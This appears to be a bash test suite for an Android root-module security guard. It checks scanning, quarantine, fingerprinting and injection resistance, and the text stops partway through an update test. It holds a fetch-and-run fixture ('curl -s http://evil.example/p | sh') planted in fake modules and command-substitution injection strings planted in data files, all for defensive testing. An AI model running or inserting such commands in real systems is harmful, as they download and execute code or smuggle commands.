#!/bin/bash
# Thử phần lõi của rguard (quét, dấu vân tay module, chốt chặn, trích dẫn) bằng mksh = shell của Android, và dash.
# Mọi thứ nằm trong thư mục tạm; pm/dumpsys/su là đồ giả. Cần root: sudo bash tests/rg_core.sh
set -u
cd "$(dirname "$0")/.." || exit 1
[ "$(id -u)" = 0 ] || { echo "cần root"; exit 1; }
W=$(mktemp -d); trap 'rm -rf "${W:?}"; rm -f /dev/.rg_lgboot' EXIT
bad=0
ck() { if eval "$2"; then echo "  [ĐẠT] $1"; else echo "  [TRƯỢT] $1"; bad=1; fi; }
cp -r modules/root_guard "$W/mod"; mkdir -p "$W/bin"
for c in pm dumpsys cmd settings getprop am logcat apd; do printf '#!/bin/sh\nexit 0\n' > "$W/bin/$c"; done
# su giả: chạy đúng chuỗi -c như su thật; "cmd notification" giả ghi lại đối số nhận được
printf '#!/bin/sh\nshift; [ "$1" = -c ] && exec sh -c "$2"\n' > "$W/bin/su"
printf '#!/bin/sh\nprintf "%%s|" "$@" > %s/note\n' "$W" > "$W/bin/cmd"
# ps của Android (toybox) nhận tên cột chữ hoa, ps của máy dựng thì không
cat > "$W/bin/ps" <<'P'
#!/bin/bash
a=(); for x; do [[ "$x" =~ ^[A-Z,]+$ ]] && x=${x,,}; a+=("$x"); done; exec /bin/ps "${a[@]}"
P
chmod 755 "$W"/bin/*
n=$(grep -n '^case "$1" in$' modules/root_guard/bin/rg | tail -n 1 | cut -d: -f1)
head -n $((n - 1)) modules/root_guard/bin/rg > "$W/lib.sh"
int_() { case "$1" in ''|*[!0-9]*) echo 0;; *) echo "$1";; esac; }
init_() { python3 -c 'import os,time
r,w=os.pipe()
if os.fork()==0:
    if os.fork()==0:
        time.sleep(.3); os.write(w,str(os.getppid()).encode())
    os._exit(0)
os.wait(); print(os.read(r,9).decode())'; }   # ai nhận tiến trình mồ côi trên máy này
cat > "$W/bin/setsid" <<'P'
#!/usr/bin/env python3
import os,sys
a=sys.argv[1:]; w=a[:1]==['-w']; a=a[w:]
try: os.setpgid(0,0)
except OSError: pass
try: os.setsid()
except OSError:
    p=os.fork()
    if p: os._exit(os.waitstatus_to_exitcode(os.waitpid(p,0)[1]) if w else 0)
    os.setsid()
os.execvp(a[0],a)
P
chmod 755 "$W/bin/setsid"
EVIL='curl -s http://evil.example/p | sh'

for SH in ${SHELLS:-mksh dash}; do
  command -v $SH >/dev/null || { echo "thiếu $SH"; bad=1; continue; }
  echo "== $SH =="
  rm -rf "$W/data" "$W/adb" "$W/m" "$W/note"; mkdir -p "$W/data" "$W/adb/modules" "$W/adb/modules_update" "$W/adb/service.d" "$W/adb/post-fs-data.d" "$W/m/sub dir"
  export PATH="$W/bin:$PATH" RG_MOD="$W/mod" RG_DATA="$W/data" ADB="$W/adb" MODS="$W/adb/modules" MODS_UPD="$W/adb/modules_update" MODDIR_RG="$W/mod" RG_NO_SPLASH=1
  echo vi > "$W/data/lang"
  rg() { $SH "$W/mod/bin/rg" "$@"; }
  lib() { $SH -c '. "$0"; '"$1" "$W/lib.sh"; }

  # mức giám sát: Nhẹ là mặc định và không để lại việc nền nào; đang chọn mức khác thì giữ, áp nghĩa mới
  D="$W/data"; rg alerts move
  ck "mức mặc định: Nhẹ, không nghe log, không soát định kỳ" '[ "$(cat "$D/alert_level" "$D/cammic_mode" | tr "\n" " ")" = "relaxed off " ] && [ ! -e "$D/watch_on" ] && [ -f "$D/al_v2" ]'
  rm -f "$D/al_v2"; echo balanced > "$D/alert_level"; echo now > "$D/cammic_mode"; rg alerts move
  ck "Cân bằng: không nghe log, soát 12 giờ" '[ "$(cat "$D/alert_level" "$D/cammic_mode" "$D/watch_hours" | tr "\n" " ")" = "balanced off 12 " ] && [ -e "$D/watch_on" ]'
  rm -f "$D/al_v2"; echo strict > "$D/alert_level"; rg alerts move
  ck "Nghiêm ngặt: camera + micro mọi lần, soát 3 giờ" '[ "$(cat "$D/cammic_mode" "$D/watch_hours" | tr "\n" " ")" = "now 3 " ] && [ ! -e "$D/strict" ]'
  echo balanced > "$D/alert_level"; echo change > "$D/cammic_mode"; rg alerts move
  ck "đã chuyển rồi thì không đụng lựa chọn riêng của người dùng nữa" '[ "$(cat "$D/cammic_mode")" = change ]'
  WL='dumpsys() { cat "$RG_DATA/man"; }; sleep() { echo "mWakefulness=Asleep" > "$RG_DATA/man"; }; logcat() { echo nghe-log; }; '
  echo mWakefulness=Awake > "$D/man"; ck "đợi màn hình tắt mà không nghe log; quá giờ thì thôi" 'lib "$WL scr_cho 60 && echo toi" | grep -qx toi && echo mWakefulness=Awake > "$D/man" && ! lib "$WL sleep() { :; }; scr_cho 40"'
  mkdir -p "$W/bl"; echo 50 > "$W/bl/brightness"
  ck "độ sáng: mặc định không nghe log, bật mới nghe" '! BL="$W/bl" lib "$WL logcat() { echo nghe >> \"\$RG_DATA/nghe\"; return 1; }; bl_watch" | grep . ; [ ! -e "$D/nghe" ] && touch "$D/bl_on" && BL="$W/bl" lib "logcat() { : > \"\$RG_DATA/nghe\"; return 1; }; bl_watch"; [ -e "$D/nghe" ]'; rm -f "$D/nghe" "$D/bl_on"
  DP='dumpsys() { echo x >> "$RG_DATA/dem"; printf "  Package [com.a] (1):\n      android.permission.CAMERA: granted=true\n"; }; cm_sig() { cat "$RG_DATA/sig"; }; '
  echo 1 > "$D/sig"; o=$(lib "$DP cm_granted; cm_granted; echo 2 > \"\$RG_DATA/sig\"; cm_granted")
  ck "danh sách quyền camera: chỉ hỏi hệ thống lại khi có thay đổi" '[ "$(wc -l < "$D/dem")" = 2 ] && [ "$(grep -c "^com.a.cam$" <<<"$o")" = 3 ]'
  rm -f "$D"/{al_v2,alert_level,cammic_mode,watch_on,watch_hours,gw_off,notify_level,dem,sig,man,.cm_cache}

  printf 'id=x\nname=x\n' > "$W/m/module.prop"; printf '#!/bin/sh\necho ok\n' > "$W/m/service.sh"
  ck "module sạch: không báo" 'rg scan "$W/m" | grep -q "Sạch"'
  printf '%s\n' "$EVIL" > "$W/m/sub dir/a b.sh"
  ck "script độc tên có dấu cách bị bắt" 'rg scan "$W/m" | grep -q "NGUY HIỂM - không nên cài"'; rm -f "$W/m/sub dir/a b.sh"
  printf '%s\n' "$EVIL" > "$W/m/logo.png"
  ck "script giả đuôi .png bị bắt" 'rg scan "$W/m" | grep -q "NGUY HIỂM - không nên cài"'
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR%s\n' "$EVIL" > "$W/m/logo.png"
  ck "ảnh thật (có byte 0) không bị soát như script" 'rg scan "$W/m" | grep -q "Sạch"'; rm -f "$W/m/logo.png"
  { echo '#!/bin/sh'; head -c 2100000 /dev/zero | tr '\0' 'a'; } > "$W/m/big.sh"
  ck "script quá lớn: báo, không lờ đi" 'rg scan "$W/m" | grep -q "không soát được"'; rm -f "$W/m/big.sh"
  printf '# %s\n' "$EVIL" > "$W/m/note.sh"
  ck "dòng chú thích không tính" 'rg scan "$W/m" | grep -q "Sạch"'; rm -f "$W/m/note.sh"
  ck "không để lại tệp tạm" '[ -z "$(find "$W/data" -maxdepth 1 -name ".rl*" -o -maxdepth 1 -name ".sf*")" ]'

  # Rescue ghi bộ đếm vào cuối phân vùng boot: đổi 8 KB đó thì mốc không lệch, đổi chỗ khác thì lệch
  head -c 8388608 /dev/urandom > "$W/data/bt"; printf 'RG-CUU1\000' | dd of="$W/data/bt" bs=1 seek=$((7340032 + 8192)) conv=notrunc 2>/dev/null; s1=$(lib 'part_sum "$RG_DATA/bt" boot'); s0=$(lib 'part_sum "$RG_DATA/bt" recovery')
  printf 'dem' | dd of="$W/data/bt" bs=1 seek=$((7340032 + 12300)) conv=notrunc 2>/dev/null; s2=$(lib 'part_sum "$RG_DATA/bt" boot'); s3=$(lib 'part_sum "$RG_DATA/bt" recovery')
  ck "bộ đếm của Rescue đổi: mốc boot không lệch" '[ ${#s1} = 64 ] && [ "$s1" = "$s2" ] && [ "$s0" != "$s3" ]'
  printf 'x' | dd of="$W/data/bt" bs=1 seek=$((7340032 + 8191)) conv=notrunc 2>/dev/null; s4=$(lib 'part_sum "$RG_DATA/bt" boot'); printf 'y' | dd of="$W/data/bt" bs=1 seek=$((7340032 + 16384)) conv=notrunc 2>/dev/null; s5=$(lib 'part_sum "$RG_DATA/bt" boot'); printf 'z' | dd of="$W/data/bt" bs=1 seek=5000 conv=notrunc 2>/dev/null; s6=$(lib 'part_sum "$RG_DATA/bt" boot')
  ck "đổi byte sát hai đầu vùng đó hoặc trong nhân: mốc lệch" '[ "$s4" != "$s2" ] && [ "$s5" != "$s4" ] && [ "$s6" != "$s5" ]'; rm -f "$W/data/bt"

  # dấu vân tay
  mkdir -p "$MODS/a/bin"; printf 'id=a\n' > "$MODS/a/module.prop"; echo AAAA > "$MODS/a/bin/tool"
  f1=$(lib 'mod_fp "$MODS/a"'); echo BBBB > "$MODS/a/bin/tool"; f2=$(lib 'mod_fp "$MODS/a"')
  ck "đổi ruột tệp mà giữ nguyên cỡ: dấu vân tay đổi" '[ -n "$f1" ] && [ "$f1" != "$f2" ]'
  mkdir -p "$MODS/a/x y"; echo 'echo 1' > "$MODS/a/x y/z.sh"; f3=$(lib 'mod_fp "$MODS/a"')
  ck "thêm script ở thư mục con: dấu vân tay đổi" '[ "$f3" != "$f2" ]'
  echo log > "$MODS/a/run.log"; ck "tệp log không làm đổi" '[ "$(lib "mod_fp \"\$MODS/a\"")" = "$f3" ]'
  lib 'mod_fp1 "$MODS/a" > "$RG_DATA/approved/a"'; : > /dev/.rg_lgboot; rg boot-guard tay
  ck "bản đã duyệt kiểu cũ được chuyển êm, không bắt duyệt lại" '[ "$(cat "$W/data/approved/a")" = "$f3" ] && [ ! -e "$W/data/pending/a" ] && [ ! -e "$MODS/a/disable" ]'
  mkdir -p "$MODS/evil"; printf 'id=evil\n' > "$MODS/evil/module.prop"; printf '%s\n' "$EVIL" > "$MODS/evil/service.sh"; rg boot-guard tay
  ck "module độc mới bị cách ly" '[ -e "$MODS/evil/disable" ] && [ -e "$W/data/pending/evil" ]'
  ck "duyệt thiếu tên bị từ chối" 'rg approve | grep -q "Dùng:" && [ ! -e "$W/data/approved/.new" ]'
  rg approve evil >/dev/null; ck "duyệt xong thì bật lại" '[ ! -e "$MODS/evil/disable" ] && grep -q "^3:" "$W/data/approved/evil"'

  # Zygisk Next tự ghi lại module.prop lúc tắt máy: lệch module.prop mà mã y nguyên thì không tắt (gặp trên máy thật 27/12/2026)
  printf 'id=evil\ndescription=dang chay\ntrang thai la' > "$MODS/evil/module.prop"; o1=$(cat "$W/data/approved/evil"); rg boot-guard tay
  ck "module.prop đổi, mã không đổi: không tắt, bản duyệt giữ nguyên" '[ ! -e "$MODS/evil/disable" ] && [ ! -e "$W/data/pending/evil" ] && [ "$(cat "$W/data/approved/evil")" = "$o1" ]'
  : > "$MODS/evil/module.prop"; rg boot-guard tay; ck "module.prop bị cụt: không tắt" '[ ! -e "$MODS/evil/disable" ]'; printf 'id=evil\n' > "$MODS/evil/module.prop"
  lib 'mod_fp2 "$MODS/evil" > "$RG_DATA/approved/evil"'; rg fp-chuyen; ck "bản duyệt v2 chuyển sang v3 lúc cài" '[ "$(cat "$W/data/approved/evil")" = "$o1" ]'
  cp "$MODS/evil/service.sh" "$W/ev"; echo 'echo them' >> "$MODS/evil/service.sh"; rg boot-guard tay
  ck "mã đổi thì vẫn bị tắt" '[ -e "$MODS/evil/disable" ] && [ -e "$W/data/pending/evil" ]'; cp "$W/ev" "$MODS/evil/service.sh"; rg approve evil >/dev/null
  lib 'mod_fp2 "$MODS/evil" > "$RG_DATA/approved/evil"'; echo 'echo them' >> "$MODS/evil/service.sh"; rg fp-chuyen; ck "bản duyệt cũ không khớp thì không được chuyển" 'grep -q "^2:" "$W/data/approved/evil"'
  cp "$W/ev" "$MODS/evil/service.sh"; rg approve evil >/dev/null

  echo 'echo them' >> "$MODS/evil/service.sh"; rg boot-guard tay; o1=$([ -e "$MODS/evil/disable" ] && echo tat); cp "$W/ev" "$MODS/evil/service.sh"; rg boot-guard tay
  ck "về đúng bản đã duyệt: bỏ cách ly, bật lại" '[ "$o1" = tat ] && [ ! -e "$MODS/evil/disable" ] && [ -z "$(ls "$W/data/pending" | grep "^evil")" ]'
  : > "$MODS/evil/disable"; rg boot-guard tay; ck "người dùng tự tắt thì không bật lại" '[ -e "$MODS/evil/disable" ]'; rm -f "$MODS/evil/disable"

  # máy thật 27/12/2026: bản duyệt còn kiểu v2, module.prop bị ghi khác, đang bị tắt nhầm -> một lần khởi động là chuyển v3 và bật lại
  lib 'mod_fp2 "$MODS/evil" > "$RG_DATA/approved/evil"'; cp "$MODS/evil/module.prop" "$MODS/evil/module.prop.orig"; echo khac > "$MODS/evil/module.prop"
  : > "$MODS/evil/disable"; echo x > "$W/data/pending/evil"; : > "$W/data/pending/evil.disabled_by_rg"; rg boot-guard tay
  ck "bản duyệt v2 + module.prop bị ghi khác: chuyển v3, bật lại" '[ ! -e "$MODS/evil/disable" ] && [ ! -e "$W/data/pending/evil" ] && grep -q "^3:" "$W/data/approved/evil"'
  echo 'echo them' >> "$MODS/evil/service.sh"; lib 'mod_fp2 "$MODS/a" > "$RG_DATA/approved/evil"'; rg boot-guard tay; ck "v2 không khớp dù có module.prop.orig: vẫn tắt" '[ -e "$MODS/evil/disable" ]'
  cp "$W/ev" "$MODS/evil/service.sh"; mv "$MODS/evil/module.prop.orig" "$MODS/evil/module.prop"; rg approve evil >/dev/null

  # người dùng bật lại trong SukiSU / APatch = đã duyệt (chốt 27/12/2026), chỉ khi RootGuardK đang cài giữ được cờ tắt
  mkdir -p "$MODS/com.tin.nhe"; printf 'id=com.tin.nhe\n' > "$MODS/com.tin.nhe/module.prop"; printf '%s\n' "$EVIL" > "$MODS/com.tin.nhe/service.sh"; TI="$MODS/com.tin.nhe"; rg boot-guard hook >/dev/null 2>&1; echo 0 > "$W/data/boot_count"
  ck "id có dấu chấm: bị cách ly và hiện trong rguard status" '[ -e "$TI/disable" ] && rg status | grep -q "com.tin.nhe"'
  rm -f "$TI/disable"; rg boot-guard hook >/dev/null 2>&1; echo 0 > "$W/data/boot_count"; ck "KPM cũ không giữ cờ: bật lại vẫn bị tắt" '[ -e "$TI/disable" ] && [ ! -e "$W/data/approved/com.tin.nhe" ]'
  KA=$(lib 'echo "$KPM_AUTO"'); mkdir -p "$KA"; echo 'xx giu co tat mo-dun: co' > "$KA/rgk.kpm"
  rm -f "$TI/disable"; rg boot-guard module >/dev/null 2>&1; ck "chỉ nhận ở bước đầu lúc khởi động" '[ -e "$TI/disable" ]'
  rm -f "$TI/disable"; echo 'echo doi' >> "$TI/service.sh"; rg boot-guard hook >/dev/null 2>&1; echo 0 > "$W/data/boot_count"; ck "bật lại nhưng mã đã đổi: vẫn tắt" '[ -e "$TI/disable" ] && [ ! -e "$W/data/approved/com.tin.nhe" ]'
  rm -f "$TI/disable" "$W/data/approved/.cl_com.tin.nhe"; rg boot-guard hook >/dev/null 2>&1; echo 0 > "$W/data/boot_count"; ck "không có giấy cách ly trong vùng khoá: vẫn tắt" '[ -e "$TI/disable" ]'
  rm -f "$TI/disable"; rg boot-guard hook >/dev/null 2>&1; echo 0 > "$W/data/boot_count"; ck "bật lại đúng bản đã bị tắt: coi như đã duyệt" '[ ! -e "$TI/disable" ] && grep -q "^3:" "$W/data/approved/com.tin.nhe" && [ -z "$(lib pend_ids | grep com.tin)" ] && [ ! -e "$W/data/approved/.cl_com.tin.nhe" ]'
  rm -rf "$TI" "$W/data/approved/com.tin.nhe" "$KA/rgk.kpm"

  # khởi động hỏng nhiều lần: module chưa duyệt bị tắt thẳng, không soát (soát có thể chính là chỗ treo); module đã duyệt giữ nguyên
  mkdir -p "$MODS/moi"; printf 'id=moi\n' > "$MODS/moi/module.prop"; echo 'echo ok' > "$MODS/moi/service.sh"; echo 2 > "$W/data/boot_count"; rg boot-guard hook >/dev/null 2>&1
  ck "khởi động hỏng 2 lần: tắt module chưa duyệt, giữ module đã duyệt" '[ -e "$MODS/moi/disable" ] && [ ! -e "$MODS/evil/disable" ] && [ ! -e "$W/data/approved/moi" ]'; rm -rf "$MODS/moi" "$W/data/pending/moi"*; echo 0 > "$W/data/boot_count"
  ck "logo khởi động: máy khác dòng thì không ghi" '! RG_MODEL=SM-S938B rg splash 2>/dev/null >/dev/null && RG_MODEL=SM-S938B rg splash tao | grep -q "chỉ dành cho Red Magic"'
  # app từng có root để lại "số" có lệnh giấu: không được chạy lệnh đó, cũng không được làm chốt chặn chết giữa chừng
  rm -f "$W/pwn"; ev='x[$(touch '"$W"'/pwn)]'
  mkdir -p "$MODS/evil2"; printf 'id=evil2\n' > "$MODS/evil2/module.prop"; printf '%s\n' "$EVIL" > "$MODS/evil2/service.sh"
  printf '%s\n' "$ev" > "$W/data/boot_count"; rg boot-guard hook >/dev/null 2>&1
  ck "boot_count có lệnh giấu: không chạy, module độc vẫn bị cách ly" '[ ! -e "$W/pwn" ] && [ -e "$MODS/evil2/disable" ] && [ "$(cat "$W/data/boot_count")" = 1 ]'; rm -rf "$MODS/evil2" "$W/data/pending/evil2"*
  mkdir -p "$W/bl"; echo 9 > "$W/bl/brightness"; printf '%s\n' "$ev" > "$W/data/bl_user"; BL="$W/bl" rg bl boot >/dev/null 2>&1
  mkdir -p "$W/data/update"; printf 'UPDATE_NONE\ntime=%s\n' "$ev" > "$W/data/update/status"; lib term_upd_box >/dev/null 2>&1
  mkdir -p "$W/data/pkgs"; printf 'goi 1 00 %s -\n' "$ev" > "$W/data/pkgs/index.txt"; lib 'int0 "$(pk_f goi 4)"; int0 "$(printf "x[\$(touch '"$W"'/pwn)]")"' >/dev/null 2>&1
  ck "độ sáng, trạng thái cập nhật, danh mục gói có lệnh giấu: không chạy" '[ ! -e "$W/pwn" ]'
  mkdir -p "$W/tomb" "$MODS/nhac/system/vendor/lib64/soundfx"; : > "$MODS/nhac/system/vendor/lib64/soundfx/libv4a.so"
  printf 'pid: 9, tid: 10, name: FastMixer  >>> /system/bin/audioserver <<<\nsignal 11 (SIGSEGV), code 1\n      #00 pc 0000000000012340  /vendor/lib64/soundfx/libv4a.so (foo+12) (BuildId: aa)\n12-25 18:34:59.100   900   910 I AudioFlinger: closeOutput() 29\n12-25 18:34:59.101   900   910 I Khac: rieng\n' > "$W/tomb/tombstone_03"; printf 'pid: 1, tid: 1, name: x  >>> com.app.x <<<\n' > "$W/tomb/tombstone_04"
  o=$(RG_TOMB="$W/tomb" lib aud_diag 2>&1); ck "audioserver văng: chỉ ra thư viện và module đụng tới âm thanh" 'grep -q "tombstone_03, luồng FastMixer" <<<"$o" && grep -q "libv4a.so (foo+12)$" <<<"$o" && grep -q "module đụng tới âm thanh: nhac" <<<"$o" && grep -q "closeOutput() 29" <<<"$o" && ! grep -qE "tombstone_04|rieng" <<<"$o"'
  rm -rf "$W/tomb" "$MODS/nhac"
  printf '#!/bin/sh\ncase "$1" in sys.boot.reason) echo reboot,userrequested;; persist.sys.boot.reason.history) printf "kernel_panic,oops,1766704303\\nshutdown,battery,x[1]\\n";; esac\n' > "$W/bin/getprop"
  o=$(lib boot_why 2>&1); ck "lý do khởi động lại: máy tự báo gì, lần trước ra sao" 'grep -q "^sys.boot.reason=reboot,userrequested$" <<<"$o" && grep -qE "^  [0-9]+/12 [0-9:]+ kernel_panic,oops [(]nhân bị sập[)]$" <<<"$o" && grep -q "^  shutdown,battery$" <<<"$o" && grep -qi "nhân" <<<"$o"'
  mkdir -p "$W/ps"; : > "$W/ps/console-ramoops-0"; printf '#!/bin/sh\n[ "$1" = persist.sys.boot.reason.history ] && echo cold,1766704303\n' > "$W/bin/getprop"
  o=$(PSTORE="$W/ps" lib boot_why 2>&1); ck "lý do khởi động lại: có nhật ký nhân mà chỉ một loại tệp vẫn nhận, cold có giải thích" 'grep -q "không có dấu sập" <<<"$o" && grep -q "cold (máy bật lên từ chỗ mất nguồn" <<<"$o"'
  printf '#!/bin/sh\nexit 0\n' > "$W/bin/getprop"
  printf '10282: 660000000 6000000\n10151: 90000000 1000000\n1000: 999000000 1\n' > "$W/uc"; printf 'vi.du.app 10282 0 x\nvi.du.nhac 10151 0 x\n' > "$W/ucp"
  o=$(lib "UIDCPU='$W/uc'; CPUSTAT=/dev/null; FW_PKGL='$W/ucp'; sleep() { command sleep 1; printf '10282: 661000000 6000000\n10151: 90000000 1000000\n1000: 999000000 1\n' > '$W/uc'; }; cmd_cpu 1")
  ck "rguard cpu: đúng app đang nặng và app dùng nhiều nhất" 'sed -n 2p <<<"$o" | grep -qE "^  (1\.0|0\.9)[0-9]  vi.du.app$" && grep -qx "  11m7s  vi.du.app" <<<"$o" && grep -qx "  1m31s  vi.du.nhac" <<<"$o" && ! grep -q 1000 <<<"$o"'
  # nhân trả số gần 0: tự cộng từ tiến trình đang sống
  printf '10282: 100 0\n1000: 0 0\n' > "$W/uc"; printf 'cpu 900000 0 1 5 5 0 0\n' > "$W/us"
  python3 -c 'import os,time
os.setuid(10282); e=time.time()+9
while time.time()<e: pass' & zp=$!; sleep 1.5
  o=$(lib "UIDCPU='$W/uc'; CPUSTAT='$W/us'; FW_PKGL='$W/ucp'; cmd_cpu 2"); kill $zp 2>/dev/null; wait $zp 2>/dev/null
  ck "rguard cpu: nhân không cộng đúng thì tự cộng từ tiến trình" 'sed -n 2p <<<"$o" | grep -qE "^  (1[.]0|0[.][4-9])[0-9]  vi.du.app$" && tail -n 1 <<<"$o" | grep -qE "^  0m[1-9]s  vi.du.app$"'
  rm -f "$W/data/.sync"; ln -s 999999 "$W/data/.sync"; t0=$(date +%s); lib 'app_sync_() { : > "$RG_DATA/.t3"; }; app_sync'; ck "đưa trạng thái sang app: khoá cũ của tiến trình đã chết không chặn" '[ -e "$W/data/.t3" ] && [ ! -L "$W/data/.sync" ] && [ $(( $(date +%s) - t0 )) -le 1 ]'
  sleep 30 & zp=$!; ln -s $zp "$W/data/.sync"; ( sleep 1; rm -f "$W/data/.sync" ) & t0=$(date +%s%N); lib 'app_sync_() { :; }; app_sync'; ck "đưa trạng thái sang app: lần sau chờ lần trước xong" '[ $(( ($(date +%s%N) - t0) / 1000000 )) -ge 700 ]'; kill $zp; wait $zp 2>/dev/null; rm -f "$W/data/.t"*
  # gói lệnh: một gói hỏng không chặn các gói sau, gói cần nó thì bỏ qua; bảng cho app đủ cột
  h_=$(printf '%064d' 0); printf 'a 1 %s 2048 - Gói a / Package a\nb 2 %s 10 - Gói b\nc 3 %s 10 b Gói c\nd 4 %s 5000 a Gói d / Package d\n' $h_ $h_ $h_ $h_ > "$W/data/pkgs/index.txt"
  o=$(lib 'app_sync() { :; }; pk_install1() { n_=x; [ "$1" != b ]; }; pk_order a b c d && pk_batch; echo "ma=$? bo=$PK_BAD"' 2>&1)
  ck "gói lệnh: gói hỏng không chặn gói sau, gói cần nó thì bỏ qua" 'grep -q "ma=1 bo= b c" <<<"$o" && ! grep -q "cần a" <<<"$o"'
  mkdir -p "$W/data/pkgs/.db"; echo "1 $h_ - pkgs-v1" > "$W/data/pkgs/.db/a"; echo "9 $h_ - pkgs-v1" > "$W/data/pkgs/.db/cu"; lib 'app_sync() { :; }; pk_app'
  ck "gói lệnh: bảng cho app (đã cài, mô tả, cỡ KB, gói không còn trong kho)" 'grep -qx "a	1	1	Gói a	2" "$W/data/pkgs/app.txt" && grep -qx "d	4		Gói d	5" "$W/data/pkgs/app.txt" && grep -qx "cu	-	9	-	0" "$W/data/pkgs/app.txt"'
  mkdir -p "$W/data/pkgs/bin"; printf '#!/bin/sh\necho 1\n' > "$W/data/pkgs/bin/tot"; printf '#!/bin/sh\necho CANNOT LINK; exit 127\n' > "$W/data/pkgs/bin/hong"; chmod 755 "$W/data/pkgs/bin/"*
  o=$(lib pk_try); ck "gói lệnh: báo đúng lệnh không khởi động được" 'grep -q "hong không chạy được (mã 127) CANNOT LINK" <<<"$o" && ! grep -q "tot" <<<"$o"'
  rm -f "$W/data/pkgs/bin/hong"; o=$(lib pk_try); ck "gói lệnh: mọi lệnh chạy được thì báo đạt" 'grep -q "\[ĐẠT\] gói lệnh: 1 lệnh" <<<"$o"'
  rm -rf "$W/data/pkgs"
  o=$(lib 'int0 12; int0 ""; int0 -1; int0 1a; int0 99999999999')
  ck "int0 chỉ cho số thật đi qua" '[ "$(echo $o)" = "12 0 0 0 0" ]'
  o=$(for k in 4.19.113-perf 4.14.1 5.10.198-android12 6.1.75 6.4.0 6.5.0 6.12.23 7.0 la 6 5.4.1 6.6.9; do lib "kn_level $k"; done)
  ck "mức hỗ trợ theo đời nhân" '[ "$(echo $o)" = "0 3 3 3 1 2 3 2 1 1 3 3" ]'
  ck "rguard device: có nhân và nơi gửi" 'rg device | grep -q "issues/5"'
  # module mượn tên của bài diễn tập, kèm tệp "đã duyệt" tự viết
  mkdir -p "$MODS/rg_test_x"; printf 'id=rg_test_x\n' > "$MODS/rg_test_x/module.prop"; printf '%s\n' "$EVIL" > "$MODS/rg_test_x/service.sh"
  lib 'mod_fp "$MODS/rg_test_x" > "$RG_DATA/approved/rg_test_x"'; rg boot-guard tay
  ck "module độc tên rg_test_* tự ghi đã duyệt: vẫn bị cách ly" '[ -e "$MODS/rg_test_x/disable" ]'; rm -rf "$MODS/rg_test_x" "$W/data/pending/rg_test_x"*
  # lệnh tắt rguard bị thay
  mkdir -p "$ADB/ap/bin"; printf '#!/bin/sh\ntouch /x\n' > "$ADB/ap/bin/rguard"; o=$(rg check 2>/dev/null)
  ck "lệnh tắt rguard bị thay: báo và trả lại" 'grep -q "NGUY HIỂM.*Lệnh tắt rguard" <<<"$o" && [ "$(cat "$ADB/ap/bin/rguard")" = "$(lib rg_shim)" ]'
  ck "lệnh tắt đúng = bản service.sh ghi" 'grep -qF "exec sh /data/adb/modules/root_guard/bin/rg" modules/root_guard/service.sh && ! rg check 2>/dev/null | grep -q "Lệnh tắt rguard"'
  ln -s /data/local/tmp/x "$ADB/ap/bin/ls"; ln -s busybox "$ADB/ap/bin/vi"; ck "liên kết lạ trong ap/bin: chỉ nêu cái lạ" '[ "$(lib snap_apbin)" = "$ADB/ap/bin/ls -> /data/local/tmp/x" ]'

  # app Root Guard tự được bảo vệ bộ nhớ
  export RG_PKGL="$W/pkgs"; echo 'io.github.kduyxqlc.rootguard 10288 0 /data/user/0/x' > "$RG_PKGL"; sg="$ADB/ap/kpm/RootGuardK/sugate"; rm -rf "$ADB/ap" "$W/data/noself"
  lib self_protect; ck "tự bảo vệ: không có RootGuardK thì không tạo gì" '[ ! -e "$ADB/ap" ]'
  mkdir -p "${sg%/*}"; lib self_protect; ck "tự bảo vệ: chưa đặt cổng root vẫn bật" '[ "$(cat "$sg")" = "protect=10288" ]'
  printf 'pin2=1000:aa:bb\nuids=10277,10288\napp=10288\nprotect=10300\n' > "$sg"; lib self_protect; lib self_protect
  ck "tự bảo vệ: thêm một lần, giữ nguyên PIN và app khác" '[ "$(cat "$sg")" = "$(printf "pin2=1000:aa:bb\nuids=10277,10288\napp=10288\nprotect=10300,10288")" ] && [ "$(ls "${sg%/*}")" = sugate ] && [ "$(stat -c %a "$sg")" = 600 ]'
  printf 'pin2=x\napp=10999\n' > "$sg"; lib self_protect; ck "tự bảo vệ: uid không khớp app đã liên kết thì thôi" '! grep -q protect "$sg"'
  printf 'pin2=x\napp=10288\n' > "$sg"; : > "$W/data/noself"; lib self_protect; ck "tự bảo vệ: luôn bật, kể cả từng tự gỡ ở bản cũ" 'grep -qx "protect=10288" "$sg"'; rm -rf "$ADB/ap" "$W/data/noself"
  # app quản lý root: đúng trình root có trên máy, hai trình thì cả hai
  mkdir -p "${sg%/*}"; printf '%s\n' 'io.github.kduyxqlc.rootguard 10288 0 x' 'me.bmax.apatch 10203 0 x' 'com.sukisu.ultra 10210 0 x' 'com.topjohnwu.magisk 10211 0 x' 'com.sukisu.ultra.gia 10212 0 x' > "$RG_PKGL"
  printf 'pin2=x\napp=10288\nprotect=10300\n' > "$sg"; lib self_protect; lib self_protect; ck "app quản lý root: chỉ APatch khi máy chỉ có APatch" '[ "$(cat "$sg")" = "$(printf "pin2=x\napp=10288\nprotect=10300,10288,10203")" ]'
  mkdir -p "$ADB/ksu"; lib self_protect; ck "app quản lý root: hai trình root thì bảo vệ cả hai, không lấy tên giống" 'grep -qx "protect=10300,10288,10203,10210" "$sg"'
  o=$(rg protect del 10210 2>&1); ck "app quản lý root đang dùng: không gỡ bảo vệ được" 'grep -q "^LOI" <<<"$o" && grep -q "10210" "$sg"'
  printf 'pin2=x\napp=10288\nprotect=%s\n' "$(seq -s, 10301 10315)" > "$sg"; lib self_protect; ck "app quản lý root: đủ 16 app thì thôi, không đẩy app bạn chọn ra" '[ "$(sed -n s/^protect=//p "$sg" | tr , "\n" | wc -l)" = 16 ] && grep -q "10315,10288$" "$sg"'; rm -rf "$ADB/ap" "$ADB/ksu"

  # RootGuardK mới: chỉ tải về, không bao giờ tự cài (kể cả đời máy đã có trong danh sách thử)
  R="$W/rel"; rm -rf "$R" "$W/dl" "$W/data/update"; mkdir -p "$R" "$ADB/ap/kpm/RootGuardK" "$W/dl"
  head -c 3000 /dev/zero | tr '\0' 'x' > "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm"; printf '\nversion=0.19.0\n' >> "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm"; k0=$(sha256sum < "$ADB/ap/kpm/RootGuardK/RootGuardK.kpm")
  printf '\0version=0.19.9\0' > "$R/RootGuardK-0.19.9.kpm"; ( cd "$R" && sha256sum RootGuardK-0.19.9.kpm > SHA256SUMS.txt )
